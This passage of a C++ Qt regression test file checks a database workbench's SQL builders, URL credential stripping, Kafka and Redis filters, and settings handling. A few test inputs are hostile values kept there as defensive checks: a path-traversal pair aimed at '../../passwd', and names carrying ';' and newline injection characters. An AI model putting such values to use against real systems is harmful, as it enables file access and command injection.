            QStringLiteral("s'1"), QStringLiteral("t'2"));
        QVERIFY(quoted.contains(QStringLiteral("s''1")));
        QVERIFY(quoted.contains(QStringLiteral("t''2")));
    }

    // Regression AW5: Invalid MySQL VECTOR dimensions & MySQL < 9 version errors; non-VECTOR ignored
    {
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(0)"), 9).valid);
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(20000)"), 9).valid);
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(abc)"), 9).valid);
        const auto v8 = quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(512)"), 8);
        QVERIFY(v8.isVectorType);
        QVERIFY(!v8.valid);
        QVERIFY(!v8.error.isEmpty());
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VARCHAR(255)"), 9).isVectorType);
    }

    // Regression AW6b: Empty PG copy table returns empty; tab delimiter escaped as E'\t'
    {
        QVERIFY(quesail::buildPostgresCopyFromStdinSql(
                    QStringLiteral("public"), QString(), {QStringLiteral("id")})
                    .isEmpty());
        const QString tsvCopy = quesail::buildPostgresCopyFromStdinSql(
            QString(), QStringLiteral("events"), {}, false, false, QLatin1Char('\t'));
        QCOMPARE(tsvCopy,
                 QStringLiteral("COPY \"events\" FROM STDIN WITH (FORMAT text, DELIMITER E'\\t');"));
    }
}

void WorkbenchRegressionTest::testSprintAXFeatures() {
    // AX1: MySQL functional index expression formatting + regular key formatting
    {
        QCOMPARE(quesail::formatMysqlIndexKeyPart(
                     quesail::DatabaseKind::MySQL, QStringLiteral("email"), {}, 64, QStringLiteral("D")),
                 QStringLiteral("`email`(64) DESC"));
        QCOMPARE(quesail::formatMysqlIndexKeyPart(
                     quesail::DatabaseKind::MySQL, {}, QStringLiteral("lower(`email`)"), {}, QStringLiteral("D")),
                 QStringLiteral("(lower(`email`)) DESC"));
    }

    // AX2: Merge consecutive single-table ALTER TABLE statements for supported dialects
    {
        const QStringList mysqlAlters{
            QStringLiteral("ALTER TABLE `users` ADD COLUMN `age` INT;"),
            QStringLiteral("ALTER TABLE `users` ADD COLUMN `bio` TEXT;"),
            QStringLiteral("ALTER TABLE `users` MODIFY COLUMN `name` VARCHAR(120);"),
            QStringLiteral("CREATE INDEX `idx_age` ON `users` (`age`);"),
            QStringLiteral("ALTER TABLE `users` DROP COLUMN `legacy`;"),
        };
        const QStringList merged = quesail::mergeSingleTableAlterStatements(
            quesail::DatabaseKind::MySQL, mysqlAlters);
        QCOMPARE(merged.size(), 3);
        QVERIFY(merged.at(0).startsWith(QStringLiteral("ALTER TABLE `users`")));
        QVERIFY(merged.at(0).contains(QStringLiteral("ADD COLUMN `age` INT,\n")));
        QVERIFY(merged.at(0).contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(120);")));
        QCOMPARE(merged.at(1), QStringLiteral("CREATE INDEX `idx_age` ON `users` (`age`);"));
        QCOMPARE(merged.at(2), QStringLiteral("ALTER TABLE `users` DROP COLUMN `legacy`;"));

        // Unsupported dialects (e.g. SQLite / SQLServer) stay unmerged
        const QStringList sqliteStmts{
            QStringLiteral("ALTER TABLE \"t\" ADD COLUMN a INT;"),
            QStringLiteral("ALTER TABLE \"t\" ADD COLUMN b INT;"),
        };
        QCOMPARE(quesail::mergeSingleTableAlterStatements(quesail::DatabaseKind::SQLite, sqliteStmts),
                 sqliteStmts);
    }

    // AX3: Safe PostgreSQL UPDATE ... FROM generator (keyed & keyless)
    {
        const auto keyed = quesail::buildPostgresUpdateFromSql(
            QStringLiteral("public"), QStringLiteral("users"), QStringLiteral("users_stage"),
            {QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("score")},
            {QStringLiteral("id")});
        QVERIFY(keyed.hasExplicitKey);
        QVERIFY(keyed.warning.isEmpty());
        QCOMPARE(keyed.sql,
                 QStringLiteral("UPDATE \"public\".\"users\" AS t\n"
                                "SET \"name\" = s.\"name\", \"score\" = s.\"score\"\n"
                                "FROM \"public\".\"users_stage\" AS s\n"
                                "WHERE t.\"id\" = s.\"id\";"));

        const auto keyless = quesail::buildPostgresUpdateFromSql(
            QStringLiteral("public"), QStringLiteral("logs"), QStringLiteral("logs_stage"),
            {QStringLiteral("ts"), QStringLiteral("msg")});
        QVERIFY(!keyless.hasExplicitKey);
        QVERIFY(!keyless.warning.isEmpty());
        QVERIFY(!keyless.sql.contains(QStringLiteral("srcON")));
        QVERIFY(keyless.sql.contains(QStringLiteral("WHERE /* TODO: specify join condition */ t.\"ts\" = s.\"ts\";")));
    }

    // AX4: PostgreSQL database & schema size catalog SQL
    {
        const QString dbSizes = quesail::buildPostgresDatabaseSizesSql(false);
        QVERIFY(dbSizes.contains(QStringLiteral("pg_catalog.pg_database_size(d.oid)")));
        QVERIFY(dbSizes.contains(QStringLiteral("WHERE NOT d.datistemplate")));

        const QString schemaSizes = quesail::buildPostgresSchemaSizesSql(true);
        QVERIFY(schemaSizes.contains(QStringLiteral("pg_catalog.pg_total_relation_size(c.oid)")));
        QVERIFY(schemaSizes.contains(QStringLiteral("n.nspname NOT IN ('pg_catalog', 'information_schema')")));
    }

    // AX5: ClickHouse join_use_nulls = 0 catalog safety guard
    {
        QCOMPARE(quesail::ensureClickHouseCatalogSafeSettings(
                     QStringLiteral("SELECT name, type FROM system.columns FORMAT JSONEachRow;")),
                 QStringLiteral("SELECT name, type FROM system.columns SETTINGS join_use_nulls = 0 FORMAT JSONEachRow;"));
        QCOMPARE(quesail::ensureClickHouseCatalogSafeSettings(
                     QStringLiteral("SELECT name FROM system.tables SETTINGS max_threads = 2;")),
                 QStringLiteral("SELECT name FROM system.tables SETTINGS max_threads = 2, join_use_nulls = 0;"));
    }

    // AX6: Dialect-specific client application name connection properties
    {
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::MySQL),
                 qMakePair(QStringLiteral("program_name"), QStringLiteral("Quesail")));
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::PostgreSQL),
                 qMakePair(QStringLiteral("application_name"), QStringLiteral("Quesail")));
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::SQLServer),
                 qMakePair(QStringLiteral("Application Name"), QStringLiteral("Quesail")));
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::Oracle),
                 qMakePair(QStringLiteral("v$session.program"), QStringLiteral("Quesail")));
    }
}

void WorkbenchRegressionTest::testSprintAXBugFixesAndRegressions() {
    // Regression AX1: Already-parenthesized expression not double-wrapped; empty returns empty
    {
        QCOMPARE(quesail::formatMysqlIndexKeyPart(
                     quesail::DatabaseKind::MySQL, {}, QStringLiteral("(lower(`email`))")),
                 QStringLiteral("(lower(`email`))"));
        QVERIFY(quesail::formatMysqlIndexKeyPart(quesail::DatabaseKind::MySQL, {}, {}).isEmpty());
    }

    // Regression AX2: Different tables are never merged across consecutive ALTER TABLE statements
    {
        const QStringList diffTables{
            QStringLiteral("ALTER TABLE `t1` ADD COLUMN a INT;"),
            QStringLiteral("ALTER TABLE `t2` ADD COLUMN b INT;"),
        };
        QCOMPARE(quesail::mergeSingleTableAlterStatements(quesail::DatabaseKind::MySQL, diffTables),
                 diffTables);
    }

    // Regression AX3 & AX5: Empty PG UPDATE FROM rejected; idempotent join_use_nulls = 0 untouched
    {
        QVERIFY(quesail::buildPostgresUpdateFromSql(
                    QString(), QString(), QStringLiteral("src"), {QStringLiteral("a")})
                    .sql.isEmpty());
        const QString alreadySafe = QStringLiteral("SELECT * FROM system.tables SETTINGS join_use_nulls = 0;");
        QCOMPARE(quesail::ensureClickHouseCatalogSafeSettings(alreadySafe), alreadySafe);
    }

    // Regression AX6: Application name strips injection chars and truncates at 63 chars
    {
        const QString dirty(QStringLiteral("My;App\nName") + QString(80, QLatin1Char('Z')));
        const auto prop = quesail::clientApplicationNameProperty(quesail::DatabaseKind::PostgreSQL, dirty);
        QCOMPARE(prop.first, QStringLiteral("application_name"));
        QCOMPARE(prop.second.size(), 63);
        QVERIFY(!prop.second.contains(QLatin1Char(';')));
        QVERIFY(!prop.second.contains(QLatin1Char('\n')));
    }
}

void WorkbenchRegressionTest::testSprintAYFeatures() {
    // AY1: MySQL DELIMITER $$ / fallback delimiter routine wrapper
    {
        const QString wrapped = quesail::wrapMysqlRoutineWithDelimiter(
            QStringLiteral("CREATE PROCEDURE p() BEGIN SELECT 1; END;"));
        QCOMPARE(wrapped,
                 QStringLiteral("DELIMITER $$\nCREATE PROCEDURE p() BEGIN SELECT 1; END$$\nDELIMITER ;"));

        const QString hasDollar = quesail::wrapMysqlRoutineWithDelimiter(
            QStringLiteral("CREATE PROCEDURE p() BEGIN SELECT '$$'; END;"));
        QVERIFY(hasDollar.startsWith(QStringLiteral("DELIMITER //\n")));
        QVERIFY(hasDollar.endsWith(QStringLiteral("END//\nDELIMITER ;")));
    }

    // AY2: Sorted MySQL privileges with 8.0 dynamic privilege descriptions
    {
        const auto privs = quesail::describeAndSortMysqlPrivileges({
            QStringLiteral("select"),
            QStringLiteral("BACKUP_ADMIN"),
            QStringLiteral("SYSTEM_USER"),
            QStringLiteral("SELECT"),
            QStringLiteral("ALTER"),
        });
        QCOMPARE(privs.size(), 4);
        QCOMPARE(privs.at(0).name, QStringLiteral("ALTER"));
        QVERIFY(!privs.at(0).dynamicPrivilege);
        QCOMPARE(privs.at(1).name, QStringLiteral("BACKUP_ADMIN"));
        QVERIFY(privs.at(1).dynamicPrivilege);
        QVERIFY(!privs.at(1).description.isEmpty());
        QCOMPARE(privs.at(2).name, QStringLiteral("SELECT"));
        QVERIFY(!privs.at(2).dynamicPrivilege);
        QCOMPARE(privs.at(3).name, QStringLiteral("SYSTEM_USER"));
        QVERIFY(privs.at(3).dynamicPrivilege);
    }

    // AY3: PostgreSQL 19+ COPY ... TO STDOUT (FORMAT json, FORCE_ARRAY true)
    {
        const auto plan = quesail::buildPostgresCopyToJsonSql(
            QStringLiteral("public"), QStringLiteral("events"), 19, true,
            {QStringLiteral("id"), QStringLiteral("payload")});
        QVERIFY(plan.supported);
        QCOMPARE(plan.sql,
                 QStringLiteral("COPY \"public\".\"events\" (\"id\", \"payload\") TO STDOUT WITH (FORMAT json, FORCE_ARRAY true);"));
    }

    // AY4: PostgreSQL schema rename DDL builder
    {
        const auto pgRename = quesail::buildRenameSchemaSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("legacy"), QStringLiteral("archive"));
        QVERIFY(pgRename.supported);
        QCOMPARE(pgRename.sql, QStringLiteral("ALTER SCHEMA \"legacy\" RENAME TO \"archive\";"));
    }

    // AY5: Dameng partitioned & sub-partitioned table metadata query
    {
        const QString sql = quesail::damengTablePartitionsMetadataSql(
            QStringLiteral("SALES"), QStringLiteral("ORDERS"), true);
        QVERIFY(sql.contains(QStringLiteral("FROM ALL_TAB_PARTITIONS p")));
        QVERIFY(sql.contains(QStringLiteral("LEFT JOIN ALL_TAB_SUBPARTITIONS sp")));
        QVERIFY(sql.contains(QStringLiteral("p.TABLE_OWNER = 'SALES' AND p.TABLE_NAME = 'ORDERS'")));
    }

    // AY6a & AY6b: Extract CREATE TABLE target & batch table structure refresh planner
    {
        const auto created = quesail::extractCreatedTableFromDdl(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("/* init */\nCREATE TABLE IF NOT EXISTS \"analytics\".\"daily_stats\" (id INT);"));
        QVERIFY(created.has_value());
        QCOMPARE(created->schema, QStringLiteral("analytics"));
        QCOMPARE(created->table, QStringLiteral("daily_stats"));

        const auto tempTbl = quesail::extractCreatedTableFromDdl(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("CREATE TEMP TABLE tmp_users (id INT);"));
        QVERIFY(tempTbl.has_value());
        QVERIFY(tempTbl->schema.isEmpty());
        QCOMPARE(tempTbl->table, QStringLiteral("tmp_users"));

        QStringList manyTables;
        for (int i = 0; i < 120; ++i)
            manyTables << QStringLiteral("tbl_%1").arg(i);
        manyTables << QStringLiteral("TBL_0"); // duplicate case-insensitive
        const auto refresh = quesail::planBatchTableStructureRefresh(manyTables, 50, 2000);
        QCOMPARE(refresh.normalizedTables.size(), 120);
        QCOMPARE(refresh.batchCount, 3);
        QVERIFY(!refresh.truncated);
    }
}

void WorkbenchRegressionTest::testSprintAYBugFixesAndRegressions() {
    // Regression AY1: Already-delimited or empty DDL stays intact
    {
        const QString delimited = QStringLiteral("DELIMITER //\nCREATE PROCEDURE p() BEGIN SELECT 1; END//");
        QCOMPARE(quesail::wrapMysqlRoutineWithDelimiter(delimited), delimited);
        QVERIFY(quesail::wrapMysqlRoutineWithDelimiter(QString()).isEmpty());
    }

    // Regression AY3 & AY4: PG < 19 rejected for COPY JSON; protected schemas / MySQL rejected for ALTER SCHEMA
    {
        const auto pg18 = quesail::buildPostgresCopyToJsonSql(QStringLiteral("public"), QStringLiteral("t"), 18);
        QVERIFY(!pg18.supported);
        QVERIFY(!pg18.error.isEmpty());

        QVERIFY(!quesail::buildRenameSchemaSql(quesail::DatabaseKind::PostgreSQL,
                                               QStringLiteral("public"), QStringLiteral("public2"))
                     .supported);
        QVERIFY(!quesail::buildRenameSchemaSql(quesail::DatabaseKind::PostgreSQL,
                                               QStringLiteral("pg_catalog"), QStringLiteral("sys2"))
                     .supported);
        QVERIFY(!quesail::buildRenameSchemaSql(quesail::DatabaseKind::MySQL,
                                               QStringLiteral("old_db"), QStringLiteral("new_db"))
                     .supported);
    }

    // Regression AY5: Empty Dameng owner/table returns empty; includeSubpartitions=false skips join
    {
        QVERIFY(quesail::damengTablePartitionsMetadataSql(QString(), QStringLiteral("T")).isEmpty());
        const QString partOnly = quesail::damengTablePartitionsMetadataSql(
            QStringLiteral("HR"), QStringLiteral("EMP"), false);
        QVERIFY(partOnly.contains(QStringLiteral("FROM ALL_TAB_PARTITIONS p")));
        QVERIFY(!partOnly.contains(QStringLiteral("ALL_TAB_SUBPARTITIONS")));
    }

    // Regression AY6a & AY6b: Non-table CREATE returns nullopt; refresh caps at maxTables cleanly
    {
        QVERIFY(!quesail::extractCreatedTableFromDdl(
                     quesail::DatabaseKind::PostgreSQL, QStringLiteral("CREATE VIEW v_a AS SELECT 1;"))
                     .has_value());
        const auto capped = quesail::planBatchTableStructureRefresh(
            {QStringLiteral("t1"), QStringLiteral("t2"), QStringLiteral("t3"),
             QStringLiteral("t4"), QStringLiteral("t5"), QStringLiteral("t6")},
            2, 5);
        QVERIFY(capped.truncated);
        QCOMPARE(capped.normalizedTables.size(), 5);
        QCOMPARE(capped.batchCount, 3);
    }
}

void WorkbenchRegressionTest::testSprintAZFeatures() {
    // AZ1: PostgreSQL URL-based multi-DB re-scoping strips credentials cleanly
    {
        QString err;
        const QString rewritten = quesail::rewritePostgresUrlDatabase(
            QStringLiteral("jdbc:postgresql://alice:secret@db.internal:5433/default_db?sslmode=require"),
            QStringLiteral("analytics"), &err);
        QVERIFY(err.isEmpty());
        QCOMPARE(rewritten,
                 QStringLiteral("jdbc:postgresql://alice@db.internal:5433/analytics?sslmode=require"));
        QVERIFY(!rewritten.contains(QStringLiteral("secret")));

        const QString nativeRewritten = quesail::rewritePostgresUrlDatabase(
            QStringLiteral("postgresql://db.internal:5432/postgres"), QStringLiteral("sales"));
        QCOMPARE(nativeRewritten, QStringLiteral("postgresql://db.internal:5432/sales"));
    }

    // AZ2: Kafka message fuzzy search & max result bounding
    {
        const QVector<quesail::KafkaMessageRecord> msgs{
            {0, 10, 1000, QStringLiteral("order-1"), QStringLiteral("created")},
            {0, 11, 2000, QStringLiteral("user-2"), QStringLiteral("order paid")},
            {1, 12, 3000, QStringLiteral("audit-3"), QStringLiteral("noop")},
            {1, 13, 4000, QStringLiteral("ORDER-4"), QStringLiteral("shipped")},
        };
        quesail::KafkaMessageFilterOptions opts;
        opts.query = QStringLiteral("order");
        opts.maxResults = 2;
        const auto res = quesail::filterKafkaMessages(msgs, opts);
        QVERIFY(res.truncated);
        QCOMPARE(res.matches.size(), 2);
        QCOMPARE(res.matches.at(0).offset, 10);
        QCOMPARE(res.matches.at(1).offset, 11);
    }

    // AZ3: Redis inline TTL human labels & persistent/expiring filters
    {
        QCOMPARE(quesail::formatRedisTtlLabel(-1), QStringLiteral("永不过期"));
        QCOMPARE(quesail::formatRedisTtlLabel(-2), QStringLiteral("不存在"));
        QCOMPARE(quesail::formatRedisTtlLabel(45), QStringLiteral("45s"));
        QCOMPARE(quesail::formatRedisTtlLabel(3665), QStringLiteral("1h 1m"));
        QCOMPARE(quesail::formatRedisTtlLabel(90000), QStringLiteral("1d 1h"));

        const QVector<quesail::RedisKeyRowSummary> rows{
            {QStringLiteral("session:1"), QStringLiteral("string"), 120, QStringLiteral("ok")},
            {QStringLiteral("config:global"), QStringLiteral("hash"), -1, QStringLiteral("4 fields")},
            {QStringLiteral("temp:cache"), QStringLiteral("string"), 7200, QStringLiteral("x")},
        };
        const auto persistent = quesail::filterRedisKeyRows(
            rows, {}, quesail::RedisTtlFilter::PersistentOnly);
        QCOMPARE(persistent.size(), 1);
        QCOMPARE(persistent.at(0).key, QStringLiteral("config:global"));

        const auto soon = quesail::filterRedisKeyRows(
            rows, {}, quesail::RedisTtlFilter::ExpiringWithinSeconds, 300);
        QCOMPARE(soon.size(), 1);
        QCOMPARE(soon.at(0).key, QStringLiteral("session:1"));
    }

    // AZ4: Preserve query tabs when disconnecting connection
    {
        const QVector<quesail::ui::WorkspaceTabCloseEntry> tabs{
            {0, QStringLiteral("p1"), true, false},
            {1, QStringLiteral("p1"), false, false},
            {2, QStringLiteral("p2"), true, false},
        };
        const auto plan = quesail::ui::planTabsOnConnectionClose(tabs, QStringLiteral("p1"), true);
        QCOMPARE(plan.size(), 3);
        QCOMPARE(plan.at(0).action, quesail::ui::TabDisconnectAction::DetachPreserveDraft);
        QCOMPARE(plan.at(1).action, quesail::ui::TabDisconnectAction::CloseTransient);
        QCOMPARE(plan.at(2).action, quesail::ui::TabDisconnectAction::KeepUntouched);
    }

    // AZ5: Per-OS-user bastion-host single-instance lock key isolation
    {
        const QString aliceA = computePerUserInstanceLockKey(QStringLiteral("Alice"), QStringLiteral("/home/alice/.quesail"));
        const QString aliceB = computePerUserInstanceLockKey(QStringLiteral("alice"), QStringLiteral("/home/alice/.quesail/"));
        const QString bob = computePerUserInstanceLockKey(QStringLiteral("bob"), QStringLiteral("/home/bob/.quesail"));
        QCOMPARE(aliceA, aliceB);
        QVERIFY(aliceA != bob);
        QVERIFY(aliceA.startsWith(QStringLiteral("quesail-user-alice-")));
    }

    // AZ6: Per-database saved SQL query directories & scoped search
    {
        const QString dirPath = quesail::buildDatabaseQueryDirectoryPath(
            QStringLiteral("/Users/demo/Queries"), QStringLiteral("prod-pg"), QStringLiteral("billing"));
        QCOMPARE(dirPath, QStringLiteral("/Users/demo/Queries/prod-pg/billing"));

        const QVector<quesail::ScopedQueryFileEntry> entries{
            {QStringLiteral("/Users/demo/Queries/prod-pg/billing/monthly_close.sql"),
             QStringLiteral("prod-pg"), QStringLiteral("billing"), {QStringLiteral("finance")}},
            {QStringLiteral("/Users/demo/Queries/prod-pg/users/audit.sql"),
             QStringLiteral("prod-pg"), QStringLiteral("users"), {QStringLiteral("finance")}},
        };
        const auto hits = quesail::searchScopedQueryFiles(
            entries, QStringLiteral("prod-pg"), QStringLiteral("billing"), QStringLiteral("finance"));
        QCOMPARE(hits.size(), 1);
        QCOMPARE(hits.at(0).database, QStringLiteral("billing"));
    }
}

void WorkbenchRegressionTest::testSprintAZBugFixesAndRegressions() {
    // Regression AZ1: Invalid DB name or non-PG URL fails safely
    {
        QString err;
        QVERIFY(quesail::rewritePostgresUrlDatabase(
                    QStringLiteral("postgresql://host:5432/db"), QStringLiteral("bad/db"), &err)
                    .isEmpty());
        QVERIFY(!err.isEmpty());
        QVERIFY(quesail::rewritePostgresUrlDatabase(
                    QStringLiteral("mysql://host:3306/db"), QStringLiteral("other"), &err)
                    .isEmpty());
    }

    // Regression AZ2: searchKey=false ignores key-only matches
    {
        const QVector<quesail::KafkaMessageRecord> msgs{
            {0, 1, 1000, QStringLiteral("needle-key"), QStringLiteral("unrelated-body")},
        };
        quesail::KafkaMessageFilterOptions opts;
        opts.query = QStringLiteral("needle");
        opts.searchKey = false;
        opts.searchValue = true;
        QVERIFY(quesail::filterKafkaMessages(msgs, opts).matches.isEmpty());
    }

    // Regression AZ4: Unsaved edits ALWAYS trigger DetachPreserveDraft even with preserveQueryTabs=false
    {
        const QVector<quesail::ui::WorkspaceTabCloseEntry> tabs{
            {0, QStringLiteral("p1"), false, true},
            {1, QStringLiteral("p1"), true, true},
        };
        const auto plan = quesail::ui::planTabsOnConnectionClose(tabs, QStringLiteral("p1"), false);
        QCOMPARE(plan.at(0).action, quesail::ui::TabDisconnectAction::DetachPreserveDraft);
        QCOMPARE(plan.at(1).action, quesail::ui::TabDisconnectAction::DetachPreserveDraft);
    }

    // Regression AZ5 & AZ6: Unsafe username bounded & path traversal neutralized
    {
        const QString longUser(QStringLiteral("u/ser name;") + QString(50, QLatin1Char('a')));
        const QString lockKey = computePerUserInstanceLockKey(longUser, QStringLiteral("/tmp/d"));
        QVERIFY(lockKey.size() <= 64);
        QVERIFY(!lockKey.contains(QLatin1Char('/')));
        QVERIFY(!lockKey.contains(QLatin1Char(';')));

        const QString safeDir = quesail::buildDatabaseQueryDirectoryPath(
            QStringLiteral("/base/queries"), QStringLiteral("../etc"), QStringLiteral("../../passwd"));
        QVERIFY(safeDir.startsWith(QStringLiteral("/base/queries/")));
        QVERIFY(!safeDir.contains(QStringLiteral("..")));
    }
}

void WorkbenchRegressionTest::testSprintBAFeatures() {
    // BA1: Dynamic SQL execution plan (\gexec)
    {
        const QVector<QStringList> rows{
            {QStringLiteral("1"), QStringLiteral("ANALYZE public.orders;")},
            {QStringLiteral("2"), QStringLiteral("   ")},
            {QStringLiteral("3"), QStringLiteral("-- cleanup\nDROP TABLE temp_old;")},
            {QStringLiteral("4")},
        };
        const auto plan = quesail::buildDynamicSqlExecutionPlan(
            quesail::DatabaseKind::PostgreSQL, rows, 1, 50, 1024 * 1024);
        QVERIFY(plan.valid);
        QCOMPARE(plan.statements.size(), 2);
        QCOMPARE(plan.skippedEmptyCells, 2);
        QVERIFY(!plan.truncated);
        QVERIFY(plan.hasDestructiveOrDdl);
        QVERIFY(!plan.warning.isEmpty());
    }

    // BA2: Cassandra CQL consistency level parsing, formatting & write validation
    {
        const auto lvl = quesail::parseCqlConsistencyLevel(QStringLiteral("local quorum"));
        QVERIFY(lvl.has_value());
        QCOMPARE(*lvl, quesail::CqlConsistencyLevel::LocalQuorum);
        QCOMPARE(quesail::formatCqlConsistencyLevel(*lvl), QStringLiteral("LOCAL_QUORUM"));
        QString reason;
        QVERIFY(quesail::isValidCqlWriteConsistency(*lvl, &reason));
        QVERIFY(reason.isEmpty());
        QCOMPARE(quesail::buildCqlConsistencyCommand(*lvl), QStringLiteral("CONSISTENCY LOCAL_QUORUM;"));

        const auto serial = quesail::parseCqlConsistencyLevel(QStringLiteral("SERIAL"));
        QVERIFY(serial.has_value());
        QVERIFY(!quesail::isValidCqlWriteConsistency(*serial, &reason));
        QVERIFY(!reason.isEmpty());
    }

    // BA3: ApplicationSettings persistence, bundle roundtrip & SqlEditor cursor advance
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString cfgPath = dir.filePath(QStringLiteral("settings.json"));

        ApplicationSettings s;
        s.themeMode = QStringLiteral("dark");
        s.advanceCursorOnLineComment = true;
        s.showResultTabTooltips = false;
        s.objectNavigation.showColumnNullability = true;
        s.objectNavigation.sortObjectsAlphabetically = true;
        s.objectNavigation.sortColumnsAlphabetically = false;
        s.objectNavigation.sortCaseInsensitive = false;
        saveApplicationSettings(cfgPath, s);

        const ApplicationSettings loaded = loadApplicationSettings(cfgPath);
        QVERIFY(loaded.advanceCursorOnLineComment);
        QVERIFY(!loaded.showResultTabTooltips);
        QVERIFY(loaded.objectNavigation.showColumnNullability);
        QVERIFY(loaded.objectNavigation.sortObjectsAlphabetically);
        QVERIFY(!loaded.objectNavigation.sortColumnsAlphabetically);
        QVERIFY(!loaded.objectNavigation.sortCaseInsensitive);

        const QByteArray bundle = exportSanitizedSettingsBundle(loaded);
        ApplicationSettings imported;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, imported, &err));
        QCOMPARE(imported.themeMode, QStringLiteral("dark"));
        QVERIFY(imported.advanceCursorOnLineComment);
        QVERIFY(!imported.showResultTabTooltips);

        QCOMPARE(quesail::ui::formatResultTabTooltip(QStringLiteral("SELECT * FROM t"), false), QString());
        QCOMPARE(quesail::ui::formatResultTabTooltip(QStringLiteral("SELECT  1\nFROM  t"), true, 32),
                 QStringLiteral("SELECT 1 FROM t"));
        QCOMPARE(quesail::ui::formatResultTabTooltip(QString(30, QLatin1Char('x')), true, 16),
                 QString(16, QLatin1Char('x')) + QStringLiteral("..."));

        SqlEditor ed;
        ed.setPlainText(QStringLiteral("SELECT 1;\nSELECT 2;\nSELECT 3;"));
        auto cursor = ed.textCursor();
        cursor.setPosition(3); // line 0, col 3
        ed.setTextCursor(cursor);
        ed.setAdvanceCursorOnLineComment(true);
        ed.toggleLineComment();
        QVERIFY(ed.toPlainText().startsWith(QStringLiteral("-- SELECT 1;")));
        QCOMPARE(ed.textCursor().blockNumber(), 1);
    }

    // BA4: BigQuery scheduled jobs & dataset routines INFORMATION_SCHEMA queries
    {
        quesail::BigQuerySavedQueryInspectOptions opts;
        opts.projectId = QStringLiteral("analytics-prod");
        opts.region = QStringLiteral("us");
        opts.dataset = QStringLiteral("billing_ds");
        opts.scheduledOnly = true;
        opts.lookbackDays = 14;
        opts.limit = 50;
        const QString jobsSql = quesail::buildBigQueryScheduledJobsSql(opts);
        QVERIFY(jobsSql.contains(QStringLiteral("`analytics-prod`.`region-us`.INFORMATION_SCHEMA.JOBS_BY_PROJECT")));
        QVERIFY(jobsSql.contains(QStringLiteral("scheduled_query_%")));
        QVERIFY(jobsSql.contains(QStringLiteral("destination_table.dataset_id = 'billing_ds'")));
        QVERIFY(jobsSql.contains(QStringLiteral("LIMIT 50;")));

        const QString routinesSql = quesail::buildBigQueryDatasetRoutinesSql(
            QStringLiteral("analytics-prod"), QStringLiteral("billing_ds"));
        QVERIFY(routinesSql.contains(QStringLiteral("`analytics-prod`.`billing_ds`.INFORMATION_SCHEMA.ROUTINES")));
    }

    // BA5: Consistent schema & connection resolution for opened .sql scripts
    {
        const QVector<quesail::ScriptFolderBinding> bindings{
            {QStringLiteral("/repo/sql/pg"), QStringLiteral("p_pg"), QStringLiteral("app_db"), QString{}},
        };
        const quesail::ScriptContextTarget active{
            QStringLiteral("p_pg"), QStringLiteral("app_db"), QStringLiteral("analytics")};
        const auto resolved = quesail::resolveOpenedScriptContext(
            QStringLiteral("/repo/sql/pg/report.sql"),
            bindings,
            active,
            {QStringLiteral("p_pg"), QStringLiteral("p_mysql")});
        QCOMPARE(resolved.source, quesail::ScriptContextSource::FolderBinding);
        QCOMPARE(resolved.target.profileId, QStringLiteral("p_pg"));
        QCOMPARE(resolved.target.database, QStringLiteral("app_db"));
        QCOMPARE(resolved.target.schema, QStringLiteral("analytics"));
        QVERIFY(resolved.preservedActiveSchema);

        const auto fallback = quesail::resolveOpenedScriptContext(
            QStringLiteral("/other/ad_hoc.sql"),
            bindings,
            active,
            {QStringLiteral("p_pg"), QStringLiteral("p_mysql")});
        QCOMPARE(fallback.source, quesail::ScriptContextSource::ActiveContext);
        QCOMPARE(fallback.target.schema, QStringLiteral("analytics"));
    }

    // BA6: MongoDB SSH tunnel URI rewrite & directConnection
    {
        const auto res = quesail::rewriteMongoUriForSshTunnel(
            QStringLiteral("mongodb+srv://alice:s3cr3t@cluster0.internal.net/orders?replicaSet=rs0&authSource=admin&tls=true"),
            QStringLiteral("127.0.0.1"), 27018, true);
        QVERIFY(res.valid);
        QVERIFY(res.forcedDirectConnection);
        QVERIFY(res.rewrittenUri.startsWith(QStringLiteral("mongodb://alice@127.0.0.1:27018/orders?")));
        QVERIFY(!res.rewrittenUri.contains(QStringLiteral("s3cr3t")));
        QVERIFY(!res.rewrittenUri.contains(QStringLiteral("replicaSet=")));
        QVERIFY(res.rewrittenUri.contains(QStringLiteral("directConnection=true")));
        QVERIFY(res.rewrittenUri.contains(QStringLiteral("authSource=admin")));
    }

    // BA7: Reserved keyword column name matching in editable result grid
    {
        QCOMPARE(quesail::normalizeEditableColumnLookupName(QStringLiteral("`t`.`level`")), QStringLiteral("level"));
        QCOMPARE(quesail::normalizeEditableColumnLookupName(QStringLiteral("[dbo].[order]")), QStringLiteral("order"));
        QCOMPARE(quesail::normalizeEditableColumnLookupName(QStringLiteral("\"schema\".\"GROUP\"")), QStringLiteral("GROUP"));

        quesail::TableDefinition schema;
        quesail::TableColumn c1;
        c1.name = QStringLiteral("id");
        quesail::TableColumn c2;
        c2.name = QStringLiteral("level");
        quesail::TableColumn c3;
        c3.name = QStringLiteral("Order");
        schema.columns = {c1, c2, c3};

        QCOMPARE(quesail::resolveEditableTableColumnIndex(schema, QStringLiteral("`level`"), quesail::DatabaseKind::MySQL), 1);
        QCOMPARE(quesail::resolveEditableTableColumnIndex(schema, QStringLiteral("\"t\".\"order\""), quesail::DatabaseKind::PostgreSQL), 2);
        QCOMPARE(quesail::resolveEditableTableColumnIndex(schema, QStringLiteral("missing_col")), -1);
    }

    // BA9: Navigator column nullability label & separate object/column sorting
    {
        quesail::NavigatorColumnLabelOptions opts;
        opts.showType = true;
        opts.showNullability = true;
        opts.showComment = true;
